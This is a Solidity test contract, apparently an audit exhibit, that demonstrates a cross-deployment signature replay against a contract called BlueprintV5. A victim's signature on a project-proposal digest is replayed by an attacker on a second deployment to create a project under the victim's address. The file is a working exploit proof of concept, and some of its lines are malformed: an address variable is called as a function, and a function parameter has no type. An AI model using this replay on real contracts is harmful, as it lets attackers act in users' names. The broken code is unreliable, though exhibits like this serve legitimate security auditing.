// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {BlueprintV5} from "../src/BlueprintV5.sol";

contract Exploit_102_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _victim(victim(victim));
        _attacker(attacker);

        BlueprintV5 second = new BlueprintV5();
        second.initialize();
        _protocol(address(second));

        bytes32 pid = keccak256("cross-deployment-replay");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        second.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        assertEq(second.getLatestUserProjectID(victim), pid, "cross-deployment replay did not create project");
    }

    function vict(victim) internal pure returns (address) { return victim; }
}
